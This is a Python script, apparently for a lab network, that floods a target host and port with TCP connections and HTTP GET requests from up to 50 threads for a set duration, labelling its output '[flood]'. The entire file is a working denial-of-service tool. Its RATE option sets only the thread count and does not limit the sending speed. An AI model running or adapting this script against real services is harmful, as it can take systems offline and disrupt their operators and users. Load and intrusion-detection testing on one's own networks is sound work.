import os
import socket
import threading
import time


def env_int(name: str, default: int) -> int:
    return int(os.environ.get(name, default))


def worker(host: str, port: int, stop_at: float, sent: list, failed: list):
    s_local = 0
    f_local = 0
    payload = b"GET / HTTP/1.0\r\nHost: target\r\n\r\n"
    while time.monotonic() < stop_at:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            s.connect((host, port))
            s.sendall(payload)
            s.close()
            s_local += 1
        except OSError:
            f_local += 1
    sent.append(s_local)
    failed.append(f_local)


def main():
    host = os.environ.get("TARGET_HOST", "172.30.0.20")
    port = env_int("TARGET_PORT", 8080)
    rate = env_int("RATE", 200)
    duration = env_int("DURATION", 20)
    threads = max(1, min(50, rate // 10))

    print(f"[flood] target={host}:{port} rate~{rate}/s duration={duration}s threads={threads}")

    sent: list[int] = []
    failed: list[int] = []
    stop_at = time.monotonic() + duration
    workers = [
        threading.Thread(target=worker, args=(host, port, stop_at, sent, failed), daemon=True)
        for _ in range(threads)
    ]
    for t in workers:
        t.start()
    for t in workers:
        t.join()

    total_sent = sum(sent)
    total_failed = sum(failed)
    print(f"[flood] done. sent={total_sent} failed={total_failed} "
          f"effective_rate={total_sent / duration:.1f}/s")


if __name__ == "__main__":
    main()
